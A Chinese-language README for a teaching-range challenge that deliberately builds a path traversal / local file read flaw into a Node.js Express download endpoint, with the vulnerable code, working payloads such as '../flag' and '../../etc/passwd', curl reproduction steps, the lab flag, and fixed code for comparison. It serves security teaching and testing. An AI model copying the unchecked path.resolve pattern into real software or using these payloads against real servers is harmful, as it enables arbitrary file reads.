# 路径遍历 / LFI（Node.js · Express · EJS · Nginx）

> CNS-A 题强化版 · 靶场场景 #9 · `path-traversal-node-express`
>
> **教学靶场声明**：本场景的应用源码**故意包含路径遍历 / 本地文件读取漏洞**。仅用于本地授权教学演练，禁止部署到公网或任何生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `path-traversal-node-express` |
| 漏洞类别 | 路径遍历 / 本地文件包含（Path Traversal / LFI），按 `meta.json` 保留为 **OWASP A01:2025** |
| 技术栈 | Node.js 20.20.2 · Express 4.21.2 · EJS 3.1.10 · Nginx 1.22.1 反向代理 |
| 难度 | medium（按 `meta.json`） |
| 应用端口 | 容器内 `3000`（Nginx，对外）；Express 仅监听容器内 `127.0.0.1:3001`；Compose 默认宿主端口 `3000`，本次验证使用 `HOST_PORT=18009` |
| 容器形态 | **单容器**（Nginx + Express/EJS），服务名 `app`，统一入口 `docker-compose.yml` |
| 资源与安全限制 | `mem_limit: 256m` / `cpus: 1.0` / `pids_limit: 256`；非 root `uid/gid 1000(node)`；`cap_drop: ALL`；`no-new-privileges:true`；`restart: "no"` |
| flag 位置 | 容器内 `/app/flag`（`0600`，属主 `node:node`），由入口脚本从环境变量 `FLAG` 写入；`/app/flag.txt` 仅保留为开发默认值回退，不对外提供 |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}`；SHA-256 摘要 + `crypto.timingSafeEqual` |
| 漏洞点 | `GET /download?file=...` 使用 `path.resolve(DOCS_DIR, req.query.file)` 后直接 `fs.stat` / `createReadStream`；未校验目录边界、未使用白名单，也未过滤 `..` 与绝对路径 |
| 准确通关 payload | **`GET /download?file=../flag`**（`..%2Fflag`、`%2e%2e%2fflag` 单次编码同样有效；`/app/flag` 绝对路径亦有效） |
| 修复对照 | 使用公开资料白名单（或 `path.relative` + `realpath` 边界校验）读取文件；不在 web 进程可读范围内存放 flag；错误统一返回不含内部路径的 404 |

### 界面风格

页面是浅色简洁的 **DocHub 文档中心**：顶部品牌栏、Hero 文案与文档插画、三张圆角资料卡片（产品手册、培训资料、季度报告）和下载按钮。页面不显示题面、难度、分值、Hint、OWASP/CWE 标签、Flag 提交表单或 `/verify` 入口；题目说明与提交 Flag 由 `fd` 平台承载。页面无任何前端脚本，全部交互为原生链接；样式文件独立加载，CSP 为 `script-src 'none'`。

![DocHub 文档中心首页](docs/evidence/01-dochub-home.png)

---

## 二、交付物清单

```
challenges/path-traversal-node-express/
├── docker-compose.yml                    # 统一调度入口（服务名 app，FLAG 注入，256m，非 root，cap_drop ALL）
├── Dockerfile                            # node:20-bookworm-slim + Nginx + npm 生产依赖；预置 /app/flag 0600
├── .dockerignore                         # 不把 docs/scripts/README/Compose 文件送进构建上下文
├── .gitignore
├── meta.json                             # 场景元数据（保持原有 id / category / A01:2025 等字段不变）
├── flag.txt                              # 开发默认 flag（生产由调度器通过 FLAG 覆盖）
├── docker/
│   ├── entrypoint.sh                     # 非 root 入口：FLAG → /app/flag(0600)，启动 Express 与 Nginx
│   └── nginx.conf                        # 反代 3000 → 127.0.0.1:3001；CSP 等安全响应头
├── src/                                  # 应用源码（Node.js 项目根）
│   ├── package.json / package-lock.json  # express 4.21.2、ejs 3.1.10，版本锁定
│   ├── app.js                            # 路由、文档下载（故意漏洞）、/healthz、/verify、错误处理
│   ├── documents.js                      # 公开资料清单（3 份）
│   ├── views/
│   │   ├── index.ejs                     # DocHub 文档中心首页（无题面/Hint/Flag 表单）
│   │   └── error.ejs                     # 400 / 404 / 413 / 500 通用错误页（不暴露内部路径）
│   ├── public/
│   │   ├── style.css                     # 浅色简洁样式（约 17.7 KB）
│   │   └── favicon.svg
│   └── docs/
│       ├── product-manual.md             # 公开资料：DocHub 产品手册 v2.4
│       ├── training-guide.txt            # 公开资料：新成员培训资料
│       └── quarterly-report.txt          # 公开资料：2026 年第四季度产品报告
├── scripts/
│   └── smoke_test.py                     # 端到端冒烟测试（仅 Python 标准库，37 项断言）
├── docs/evidence/
│   ├── 01-dochub-home.png                # 首页截图（Edge 无头，1440×1220）
│   ├── 02-doc-not-found.png              # 不存在文档的 404 页面截图
│   ├── smoke-test-output.txt             # 主实例最终冒烟输出（37/37）
│   ├── custom-flag-smoke-test-output.txt # 自定义 FLAG 实例 B 冒烟输出（37/37）
│   ├── custom-flag-cross-verify.txt      # A/B 两实例的 flag 与 /verify 交叉验证
│   ├── build-output.txt                  # 最终镜像构建输出
│   ├── compose-up-output.txt             # 最终容器重建/启动与 ps 输出
│   ├── custom-instance-up-output.txt
│   ├── custom-instance-down-output.txt
│   ├── http-probes.txt                   # curl 真实 HTTP 请求/响应摘录
│   ├── edge-probes.txt                   # NUL、目录、对象参数、/etc/passwd 等补充边界探测
│   ├── runtime-inspection.txt            # 非 root、capabilities、文件权限、内存、日志不泄露的实测记录
│   └── verification-report.md            # 完整验证报告
└── README.md                             # 本文档
```

`meta.json` 保留原有字段（`id`、`category`、`owasp` 等均未改动，`hint` 也保持原值），完整内容如下：

```json
{
  "id": "path-traversal-node-express",
  "name": "路径遍历（Node.js）",
  "category": "路径遍历",
  "owasp": "A01:2025",
  "techStack": {
    "language": "Node.js",
    "framework": "Express",
    "server": "Node.js"
  },
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 3000,
  "memoryLimit": "256m",
  "flagType": "env",
  "verifyPath": "/verify",
  "difficulty": "medium",
  "hint": "下载接口通过文件名读取文件，尝试跳出公开文件目录读取 flag。",
  "timeoutMinutes": 30
}
```

开发默认 flag：`flag{dev_path_traversal_node_express_2026}`（`flag.txt` 与 Compose 默认值一致）。

---

## 三、架构与启动流程

```
┌──────────────── 单个 Docker 容器 cns-path-traversal-app-1（uid/gid 1000，mem 256m）────────────────┐
│                                                                                                  │
│  宿主 HOST_PORT（本次验证 18009，默认 3000） ──▶  Nginx 1.22.1（0.0.0.0:3000，唯一对外端口）         │
│                                                     │ proxy_pass http://127.0.0.1:3001            │
│                                                     ▼                                              │
│                                      Express 4.21 + EJS（仅监听 127.0.0.1:3001）                    │
│                                        ├─ GET  /               DocHub 首页（EJS `<%= %>` 转义输出）  │
│                                        ├─ GET  /static/*       /app/public（style.css、favicon.svg） │
│                                        ├─ GET  /download       读取 /app/docs 下文件（故意漏洞）      │
│                                        ├─ GET  /healthz        {"status":"UP","app":"UP",...}        │
│                                        └─ POST /verify         恒定时间比较环境变量 FLAG             │
│                                                                                                  │
│  /app/docs/                 公开资料（3 份，仅由 /download 读取，不作为静态目录暴露）                 │
│  /app/public/               仅 CSS 与 favicon 静态资源                                              │
│  /app/flag                  0600 node:node，入口脚本写入；不在公开目录、无直接路由                     │
│  /app/flag.txt              644 root:root，镜像内开发默认值回退，仅在 FLAG 为空时读取                   │
│                                                                                                  │
└──────────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 3.1 镜像构建（`Dockerfile`）

1. 基础镜像 `node:20-bookworm-slim`（Node 20.20.2 / Debian 12）；从 Debian 主仓库安装 `nginx`（1.22.1）与 `ca-certificates`，带 5 次重试。
2. `npm ci --omit=dev` 按 `src/package-lock.json` 安装 Express 4.21.2 与 EJS 3.1.10（仅这两个顶层生产依赖）。
3. 复制 `src/` 到 `/app`（含 `app.js`、`documents.js`、`views/`、`public/`、`docs/`），复制 Nginx 配置与入口脚本，复制 `flag.txt`。
4. 预置空 `/app/flag` 为 `node:node 0600`（运行时由 uid 1000 入口脚本覆盖写入）；`/app` 本身保持 root 所有，入口进程不能在该目录随意创建文件。
5. `USER 1000:1000`，`EXPOSE 3000`，`ENTRYPOINT ["/app/entrypoint.sh"]`。无 root 常驻进程。

### 3.2 启动流程（`docker/entrypoint.sh`）

1. 读取 `FLAG`；为空时回退 `/app/flag.txt`（仅开发场景；Compose 默认注入开发默认值）。去掉末尾 `\r` / `\n`，为空则启动失败。
2. 以 `umask 077` 将当前值写入 `/app/flag`，再 `chmod 600 /app/flag`；随后 `export FLAG`。全过程不打印 flag 值。
3. 创建 `/home/node/nginx` 下的日志与临时目录，启动 `node /app/app.js`（127.0.0.1:3001）和 `nginx -g 'daemon off;'`（0.0.0.0:3000）。
4. `wait -n` 监控两个子进程；收到 `SIGTERM` / `SIGINT` 或任一子进程退出时清理另一个并退出。容器 `stop_grace_period: 10s`。

### 3.3 Nginx 与路径边界

- Nginx 只做反向代理与安全响应头，不直接读取 `/app/docs` 或 `/app/flag`，也没有把 `/app` 作为静态根目录。
- 反向代理会把查询串原样转发给 Express；因此 `?file=../flag` 中的 `../` 不会被 Nginx 归一化或拦截，最终由 Express 的 `req.query.file` 交给 `path.resolve`。
- 站点无前端脚本；Nginx 统一添加 `Content-Security-Policy`（`default-src 'self'; script-src 'none'; style-src 'self'; ...`）、`X-Content-Type-Options: nosniff`、`X-Frame-Options: DENY`、`Referrer-Policy: no-referrer`，并关闭 `server_tokens`；Express 关闭 `X-Powered-By`。

---

## 四、快速开始

在场景目录 `challenges/path-traversal-node-express/` 下执行。Windows PowerShell 中调用原生 curl 时使用 `curl.exe`。

```powershell
# 构建并启动（默认宿主端口 3000）
docker compose up -d --build

# 查看状态与日志
docker compose ps
docker compose logs -f app

# 浏览器访问
# http://127.0.0.1:3000

# 健康检查（经 Nginx → Express）
curl.exe -sS http://127.0.0.1:3000/healthz
# {"status":"UP","app":"UP","service":"dochub"}

# 停止并销毁实例
docker compose down
```

本次实际验证使用唯一项目名与宿主端口（默认端口 3000 可能被本仓库其他场景占用）：

```powershell
$env:HOST_PORT = '18009'
docker compose -p cns-path-traversal up -d --build
docker compose -p cns-path-traversal ps
# 浏览器访问 http://127.0.0.1:18009
Remove-Item Env:HOST_PORT
```

最终运行实例为：项目 `cns-path-traversal`、容器 `cns-path-traversal-app-1`、镜像 `cns-range/path-traversal-node-express:latest`、`18009→3000`、healthy。验证结束后保持该主实例运行。

### 4.1 注入自定义 flag（调度器等价操作）

```powershell
# PowerShell
$env:FLAG = 'flag{my-unique-path-traversal-flag}'
$env:HOST_PORT = '18089'          # 可选；默认 3000
docker compose -p my-dochub-project up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
# Bash / Git Bash
FLAG='flag{my-unique-path-traversal-flag}' HOST_PORT=18089 \
  docker compose -p my-dochub-project up -d --build
```

入口脚本每次启动都会用当前 `FLAG` 覆盖 `/app/flag`；`/verify` 比较当前进程环境变量 `FLAG`。已实测主实例 A（开发默认值）与临时实例 B（自定义 flag）互相隔离，见第七、九节。

### 4.2 调度器对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | Compose service `app`；镜像 `cns-range/path-traversal-node-express:latest` |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | 未设置 `container_name`，用不同 `-p` 项目名并发；已实测 `cns-path-traversal` 与 `cns-path-traversal-custom` 并存 |
| flag 注入 | 环境变量 `FLAG=<唯一值>`（`meta.flagType=env`）；入口写入 `/app/flag`，应用用同一环境变量做校验 |
| flag 回退 | 未注入时 Compose 给出与 `flag.txt` 一致的开发默认值；生产必须显式注入唯一值 |
| 端口 | 容器内 `3000`；`HOST_PORT` 可覆盖宿主端口（`HOST_PORT=0` 可让 Docker 随机分配）；最终以 `meta.appPort=3000` 为准 |
| 通关校验 | `POST /verify`，`Content-Type: application/json`，请求体 `{"flag":"用户提交值"}`，按响应 `passed` 布尔值记录通关 |
| 健康检查 | `GET /healthz` 返回 200 `{"status":"UP","app":"UP","service":"dochub"}`；Compose 使用 `node -e fetch(...)` 探测 |
| 资源限制 | `mem_limit: 256m`、`cpus: 1.0`、`pids_limit: 256`、`user: "1000:1000"`、`cap_drop: ALL`、`no-new-privileges:true`；调度器可按 `meta.memoryLimit` 覆盖内存，但不要放宽安全选项 |
| 数据生命周期 | 无数据库、无卷；资料与 CSS 烘焙在镜像中，flag 文件由入口在启动时写入。`restart` 会重新执行入口；重建实例（`down` 后 `up`）可注入新的 `FLAG`；平台通关记录由平台保存 |
| 说明 | `/verify` 无须登录，是否可提交由平台控制；不要把实例直接暴露到公网 |

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | DocHub 文档中心首页（浅色业务页面）。展示 3 份公开资料的名称、简介、分类、版本、更新日期、文件大小与下载链接；无题面、Hint、分值、Flag 表单、`/verify` 入口 |
| GET | `/static/style.css` | 浅色页面样式（`text/css; charset=UTF-8`，`Cache-Control: public, max-age=3600`） |
| GET | `/static/favicon.svg` | 站点图标（`image/svg+xml`） |
| GET | `/download?file=<文件名>` | 下载公开资料。成功 `200`，带正确的 `Content-Type`、`Content-Disposition: attachment; filename="..."`、`Content-Length`，响应体为原文件字节；**故意存在路径遍历**，见第六节 |
| GET | `/healthz` | 健康检查，`200 {"status":"UP","app":"UP","service":"dochub"}`；不包含 flag、绝对路径或资料清单 |
| POST | `/verify` | **通关校验**：JSON `{"flag":"..."}` → `200 {"passed":true|false}`。缺失、空串、非字符串、错误值、畸形 JSON、非 JSON 请求体均返回 `{"passed":false}`；不回显期望值 |
| GET | 其他路径 | 统一 `404` 友好错误页（内容不含绝对路径、堆栈或运行时信息） |

### 5.1 `GET /download?file=<文件名>`

公开资料与预期响应（本次实测）：

| 文件名 | 页面标题 | `Content-Type` | 字节数 | `Content-Disposition` |
|---|---|---|---|---|
| `product-manual.md` | DocHub 产品手册 v2.4 | `text/markdown; charset=utf-8` | 3999 | `attachment; filename="product-manual.md"` |
| `training-guide.txt` | 新成员培训资料 | `text/plain; charset=utf-8` | 3861 | `attachment; filename="training-guide.txt"` |
| `quarterly-report.txt` | 2026 年第四季度产品报告 | `text/plain; charset=utf-8` | 3597 | `attachment; filename="quarterly-report.txt"` |

错误与边界：

| 输入 | 响应 |
|---|---|
| 缺少 `file` 参数、`file=` 为空、`file` 为空白的字符串 | `400` 友好错误页「下载参数有误」 |
| `file` 为数组（如 `file[]=...`）或对象 | `400` 友好错误页 |
| 文件不存在、路径解析后是目录、含 NUL 字节、无权限读取、`ENAMETOOLONG` 等 | `404` 友好错误页「未找到该文档」，不崩溃、不泄露绝对路径 |
| 公开资料名 | `200`，正确的类型与附件头 |
| `../flag`、`..%2Fflag`、`%2e%2e%2fflag`、`/app/flag` | **`200`，返回运行时 flag（故意漏洞）** |

### 5.2 `POST /verify`

```powershell
$body = @{ flag = 'flag{dev_path_traversal_node_express_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri 'http://127.0.0.1:18009/verify' `
  -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed":true}
```

```bash
curl -s -X POST http://127.0.0.1:18009/verify \
  -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_path_traversal_node_express_2026}"}'
# {"passed":true}
```

校验语义：

- 仅接受字符串 `flag`；提交值与期望值都去除首尾空白。
- 期望值为空、提交值为空或全部为空白、缺失、非字符串，均返回 `false`。
- 比较方式：分别对提交值与当前 `FLAG` 计算 SHA-256（固定 32 字节摘要），再用 `crypto.timingSafeEqual` 比较；不使用 `===`，也不因长度不同提前返回。提交值/期望值原文不出现在响应中。
- JSON 解析失败（包括不完整 JSON）与溢出 `16kb` 限制的 `/verify` 请求返回 `200 {"passed":false}`；`text/plain` 等非 JSON 请求不会解析出 `flag`，同样返回 `false`。

---

## 六、漏洞说明

### 6.1 漏洞位置与成因

位置：`src/app.js` 的 `GET /download` 与 `streamDocument()`。

```js
app.get('/download', (req, res) => {
  const requested = req.query.file;
  if (typeof requested !== 'string' || requested.trim() === '') {
    return res.status(400).render('error', { /* 下载参数有误 */ });
  }

  // 故意保留的漏洞：直接把用户提供的文件名交给 path.resolve，未校验目录边界
  const filePath = path.resolve(DOCS_DIR, requested);
  return streamDocument(res, filePath);
});
```

`DOCS_DIR` 是 `/app/docs`，`streamDocument()` 对解析结果直接 `fs.stat` 并 `fs.createReadStream`。应用没有做以下任何一项：

- 校验 `path.resolve` 的结果是否仍位于 `DOCS_DIR` 内（例如 `startsWith(DOCS_DIR + path.sep)` 或 `path.relative`）；
- 对文件名使用白名单（`product-manual.md` 等三份公开资料）；
- 去掉 `../`、绝对路径前缀或做规范化后再校验；
- 解析符号链接的真实路径（`realpath`）；
- 将公开资料与可读取的敏感文件隔离到不同权限域。

参数校验只检查了「`file` 是否为非空字符串」，这是业务入口的必填校验，**不是**路径安全校验。

### 6.2 为什么 `?file=../flag` 能读到 flag

`DOCS_DIR = /app/docs`，而入口脚本把运行时 flag 写入 `/app/flag`。于是：

```js
path.resolve('/app/docs', '../flag')            // => '/app/flag'
path.resolve('/app/docs', '../../app/flag')     // => '/app/flag'
path.resolve('/app/docs', '/app/flag')          // => '/app/flag'（path.resolve 遇到绝对路径会重置）
```

应用随后以运行用户 `node`（uid 1000）读取 `/app/flag`。该文件属主正是 `node:node`、权限 `600`，因此应用进程可以读取；`streamDocument()` 把文件内容作为附件发回。浏览器或 curl 收到的响应体就是：

```text
flag{dev_path_traversal_node_express_2026}
```

路径解析细节：

- Express 的查询解析器（`qs`）在进入路由前会对查询参数做**单次** URL 解码：
  - `?file=../flag` → 原始字符串 `../flag`；
  - `?file=..%2Fflag` → `../flag`；
  - `?file=%2e%2e%2fflag` → `../flag`；
  - `?file=%252e%252e%252fflag` → 字面量 `%2e%2e%2fflag`（不再二次解码，`fs.stat` 找不到该文件，返回 404）。
- Nginx 把请求行中的查询串原样转发给 Express，不会替应用「清洗」`../`。因此主 payload 直接放在查询参数中即可。
- 因为使用的是 `path.resolve`（而不是先 `path.join`），绝对路径参数也会替换掉 `/app/docs` 前缀：`?file=/app/flag` 同样返回 flag；`?file=../../etc/passwd` 可读取容器内 uid 1000 可读的任意文件（`edge-probes.txt` 实测 `200`、878 字节），这说明漏洞本质是**任意本地文件读取**，flag 只是其中教学目标。

`streamDocument()` 在成功时返回：

```text
HTTP/1.1 200 OK
Content-Type: application/octet-stream
Content-Length: 42
Content-Disposition: attachment; filename="flag"
Cache-Control: private, no-store

flag{dev_path_traversal_node_express_2026}
```

响应中没有任何目录列表或堆栈；错误路径统一返回 404 页面。

### 6.3 flag 的保护方式与边界

- 运行时 flag 位于 `/app/flag`，`0600 node:node`，在镜像构建时以空的 `node:node 600` 文件预置；容器启动时由入口脚本以 `umask 077` 写入并 `chmod 600`。`/app`、`/app/docs`、`/app/public` 均为 root 所有，入口无法在 `/app` 创建任意文件。
- `/app/flag` 不在任何静态目录中：`/app/public` 只含 CSS/favicon，`/app/docs` 只含三份公开资料；Nginx 也不直接提供 `/app` 文件。
- 没有 `/flag`、`/flag.txt`、`/app/flag`、`/static/flag`、`/docs/flag` 等路由；这些地址实测均为 `404`，响应不含 flag。
- Flag 只通过环境变量 `FLAG` 注入；Compose 未注入时使用 `flag{dev_path_traversal_node_express_2026}`。入口、Express 日志与 Nginx 访问日志均不打印 flag 值（实测日志中 `flag{` 计数为 0）。
- `/app/flag.txt` 是镜像内开发回退文件（644、开发默认值），仅在 `FLAG` 为空且没有 Compose 注入时被入口读取；生产调度必须注入唯一值；注入后真实值仅存在于 `/app/flag`（0600）与进程环境变量中。
- `/verify` 只返回布尔值，不回显期望值；平台通过该接口记录通关。

### 6.4 没有额外引入其他漏洞类型

- 模板：`index.ejs` / `error.ejs` 中所有变量均用 `<%= %>` 转义；渲染数据来自服务端固定清单与固定错误文案，用户输入（`file` 参数）不进入 HTML 模板，因此不存在反射/存储型 XSS 或模板注入。
- 前端：页面没有任何 `<script>`、内联事件处理器或 `eval`；CSP 明确 `script-src 'none'`，静态资源仅同源 CSS 与 SVG。
- 服务端：没有 `child_process`、shell 命令、`eval`、动态 `require` 或反序列化；用户输入唯一的用途是作为文件系统路径参数。Flag 读取完全依靠越出公开资料目录的本地文件读取。
- 错误处理不返回堆栈、绝对路径或内部模块信息；`X-Powered-By` 已关闭。

---

## 七、攻击步骤（已逐项实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:18009/`（默认端口时为 `http://127.0.0.1:3000/`），看到浅色的 **DocHub 文档中心**：三张资料卡片与「下载文件」按钮。页面没有题面、Hint、Flag 表单或 `/verify` 入口。
2. 先点任意公开资料（如「DocHub 产品手册 v2.4」）的「下载文件」，浏览器应下载 `product-manual.md`，说明业务下载正常。
3. 在浏览器地址栏访问准确 payload：

   ```text
   http://127.0.0.1:18009/download?file=../flag
   ```

   浏览器会下载一个名为 `flag`、无扩展名的附件（`Content-Disposition: attachment; filename="flag"`，`Content-Type: application/octet-stream`）。用文本编辑器打开该文件，内容即当前实例的 flag（默认开发值为 `flag{dev_path_traversal_node_express_2026}`；调度器注入时为其自定义值）。

   也可使用单次 URL 编码的等价 payload：`?file=..%2Fflag`、`?file=%2e%2e%2fflag`；`?file=/app/flag` 也有效。
4. 将读到的 flag 在 `fd` 平台的「提交 Flag」中提交（平台会调用实例的 `POST /verify`）；本地可直接调用 `/verify`，正确值返回 `{"passed":true}`。页面本身不提供提交框。

> 截图：[`01-dochub-home.png`](docs/evidence/01-dochub-home.png) 为首页；[`02-doc-not-found.png`](docs/evidence/02-doc-not-found.png) 为下载不存在文档时的 404 页面。

### 7.2 命令行 / 脚本复现

PowerShell（默认开发 flag；实际实例请替换为注入值；`-UseBasicParsing` 用于兼容 Windows PowerShell）：

```powershell
$base = 'http://127.0.0.1:18009'

# 1) 健康检查
curl.exe -sS "$base/healthz"
# {"status":"UP","app":"UP","service":"dochub"}

# 2) 正常下载公开资料（应得到原件内容）
curl.exe -sS -D - -o NUL "$base/download?file=product-manual.md"

# 3) 路径遍历读取 /app/flag
curl.exe -sS "$base/download?file=../flag"
# flag{dev_path_traversal_node_express_2026}

# 4) 编码与绝对路径变体
curl.exe -sS "$base/download?file=..%2Fflag"
curl.exe -sS "$base/download?file=%2e%2e%2fflag"
curl.exe -sS "$base/download?file=/app/flag"

# 5) 提交 flag（PowerShell 下建议用 Invoke-WebRequest，避免 curl 参数引号被剥离）
$body = @{ flag = 'flag{dev_path_traversal_node_express_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' `
  -Body $body -UseBasicParsing).Content
# {"passed":true}
```

Bash / Git Bash 等价命令：

```bash
curl -sS http://127.0.0.1:18009/healthz
curl -sS 'http://127.0.0.1:18009/download?file=../flag'
curl -sS -X POST http://127.0.0.1:18009/verify \
  -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_path_traversal_node_express_2026}"}'
# {"passed":true}
```

本机真实验证摘要（默认开发 `FLAG=flag{dev_path_traversal_node_express_2026}`）：

```text
# GET /download?file=../flag
HTTP 200  Content-Type: application/octet-stream  Content-Length: 42
Content-Disposition: attachment; filename="flag"
flag{dev_path_traversal_node_express_2026}

# GET /download?file=..%2Fflag   /  ?file=%2e%2e%2fflag   /  ?file=/app/flag
同 42 字节 flag

# GET /download?file=%252e%252e%252fflag（双重编码）
HTTP 404

# POST /verify {"flag":"flag{dev_path_traversal_node_express_2026}"}
HTTP 200 {"passed":true}

# POST /verify {"flag":"flag{definitely_wrong_value}"}
HTTP 200 {"passed":false}
```

> 说明：在 Windows PowerShell 中，把含双引号的 JSON 直接内联给 `curl.exe -d` 时，原生参数引号可能被剥离，导致服务端收到非法 JSON 而返回 `false`；因此本仓库的自动化验证使用 Python 标准库发送 JSON，手工验证推荐 `Invoke-WebRequest`（带 `-UseBasicParsing`）或 `curl --data-binary "@file"`。这属于调用端引号问题，不是 `/verify` 的行为差异。

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18009 `
  --expected-flag "flag{dev_path_traversal_node_express_2026}"
```

脚本仅使用 Python 3 标准库，按健康检查、首页约束、静态资源与安全响应头、3 份公开资料正常下载、非法参数/404、直接访问 flag 路径不可得、公开资料不被静态直出、`../flag`（含编码与绝对路径变体）真实利用、附件头、双重编码负向对照、`/verify` 正反例与畸形输入、利用后业务与健康回归共 **37 项断言**逐项输出 `[PASS]`；全部通过时退出码为 0。主实例最终实测 **37/37 通过**，输出存档于 [`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。

---

## 八、修复对照

| 根因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| 直接把用户文件名交给 `path.resolve(DOCS_DIR, file)` 后读取 | **白名单**：只允许已登记的公开资料名；或解析后使用 `path.relative` / `realpath` 强制边界 | `if (!ALLOWED.has(requested)) return 404;`；解析后 `relative` 不能以 `..` 开头、必须是相对路径且非空 |
| `path.resolve` 遇到绝对路径会重置前缀，`/app/flag` 可直接读取 | 先拒绝绝对路径与盘符/UNC 形式，再在白名单内 `path.join` / `resolve` 并做边界校验 | `path.isAbsolute(requested)` 直接拒绝；白名单本身即阻断 `/app/flag` |
| 只过滤字符串 `../` 容易绕过（编码、绝对路径、符号链接、重复分隔符） | 不依赖黑名单/字符串替换；统一在规范化后的真实路径上判断边界 | 用 `fs.realpathSync` 解析目录与候选文件后 `path.relative(base, candidate)`；拒绝空、`..` 前缀、绝对路径 |
| `/app/docs` 下可能被放入符号链接指向外部 | **真实路径校验**或禁止符号链接；资料目录只读、由构建产生 | 校验 `realpath` 结果仍在 `realpath(DOCS_DIR)` 内；本交付资料目录为构建产物、不含符号链接 |
| flag 与业务进程同权限可读 | 纵深防御：把 flag 放到业务进程不可读的隔离服务/密钥管理，或至少不与公开目录处于同一可读域 | 生产不应让 web 进程能读取明文 flag；`/verify` 可由隔离的校验服务完成。本靶场为了可验证漏洞，仍让应用读取 `/app/flag` |
| 错误回显路径/堆栈 | 统一 404 页面，不返回绝对路径、堆栈、文件内容之外的信息 | 已实现：不存在、目录、NUL、无权限统一 404 |
| 编码遍历绕过 WAF 规则 | WAF/黑名单只能作为纵深防御；**根因是缺少授权边界校验** | 先修复白名单/边界校验；不要用「替换 `../`」或仅检查原始 query 的方式 |

### 8.1 安全实现示例

优先使用公开资料白名单（最不容易出错）：

```js
const path = require('node:path');
const fs = require('node:fs');

const DOCS_DIR = path.join(__dirname, 'docs');
const ALLOWED_FILES = new Set([
  'product-manual.md',
  'training-guide.txt',
  'quarterly-report.txt',
]);

app.get('/download', (req, res) => {
  const requested = req.query.file;
  if (typeof requested !== 'string' || !ALLOWED_FILES.has(requested)) {
    return res.status(404).render('error', { /* 未找到该文档 */ });
  }

  const filePath = path.join(DOCS_DIR, requested);
  // 双保险：解析后的路径必须仍在公开资料目录内（即使白名单未来被放宽）。
  const relative = path.relative(DOCS_DIR, filePath);
  if (!relative || relative.startsWith('..') || path.isAbsolute(relative)) {
    return res.status(404).render('error', { /* 未找到该文档 */ });
  }
  // 如目录内可能存在符号链接，再对 realpath 做同样边界校验。
  return streamDocument(res, filePath);
});
```

如果业务确实需要「下载任意公开资料」，无法维护白名单，则至少应基于真实路径做边界校验：

```js
function resolveAllowedDocument(requested) {
  if (typeof requested !== 'string' || requested.length === 0) return null;
  if (requested.includes('\0') || path.isAbsolute(requested)) return null;

  const base = fs.realpathSync(DOCS_DIR);
  let candidate;
  try {
    candidate = fs.realpathSync(path.resolve(base, requested));
  } catch {
    return null;                       // 不存在或不可访问
  }
  const relative = path.relative(base, candidate);
  if (!relative || relative.startsWith('..') || path.isAbsolute(relative)) {
    return null;                       // 越出公开目录
  }
  const stat = fs.statSync(candidate);
  return stat.isFile() ? candidate : null;
}
```

修复后建议回归验证：

- `?file=../flag`、`..%2Fflag`、`%2e%2e%2fflag`、`/app/flag`、`../../etc/passwd`、双重编码、NUL 字节均应被拒绝（建议统一 404），响应中不得出现 flag。
- 其它 3 份公开资料仍以正确 `Content-Type`、`Content-Disposition` 与字节内容下载。
- 首页、`/healthz`、`/verify` 行为不变；`/verify` 对正确 flag 仍为 `true`，对错误/缺失/空值/非字符串为 `false`。
- 检查资料目录内是否被植入符号链接；必要时忽略/拒绝符号链接。

本交付保留漏洞版供教学使用，上述修复代码仅作文档对照，未在运行时启用。

---

## 九、验证记录

测试环境：Windows 11 · Docker 29.10.2 / Compose v5.8.1 · 镜像基于 `node:20-bookworm-slim` · 容器内 Node 20.20.2 / Nginx 1.22.1 / Express 4.21.2 / EJS 3.1.10 · Python 3.14.7（仅标准库）· Microsoft Edge 159 无头模式（1440×1220 截图）。完整证据见 [`verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 结果 |
|---|---|
| 镜像构建 | ✅ `cns-range/path-traversal-node-express:latest` 构建成功，镜像 ID / 标签 digest `sha256:dce8b0e6990b8ad745eb0329d4fbe8ccd8ef5d5b14c3e1f73ede8b443cd5defd`，327,573,754 字节 ≈ 312.4 MiB；Node 20.20.2 + Nginx 1.22.1 + 2 个生产依赖 |
| Compose 配置 | ✅ `docker compose -p cns-path-traversal config -q` 通过；`HOST_PORT=18009` 解析为 `18009:3000`；内存 268,435,456 字节、cpus 1、pids 256、user `1000:1000`、`cap_drop: ALL`、`no-new-privileges`、`restart: no` |
| 最终实例 | ✅ 项目 `cns-path-traversal`，容器 `cns-path-traversal-app-1`，镜像标签 digest 与容器 Image ID 一致（强制重建后），`Up ... (healthy)`，仅发布 `18009→3000` |
| 健康检查 | ✅ `GET /healthz` 经 Nginx → Express 返回 `200 {"status":"UP","app":"UP","service":"dochub"}`；无 flag |
| 首页与业务页面 | ✅ 标题 `DocHub 文档中心`，14033 字节；三张资料卡片、三枚下载按钮；无题面/Hint/Flag 表单/`/verify` 入口；无 flag |
| 静态资源 | ✅ `style.css` `200 text/css; charset=UTF-8`（17734 字节，浅色样式规则含 `.doc-card`、`.download-btn`、`#f4f7fb`）；`favicon.svg` `200 image/svg+xml`；无 500 |
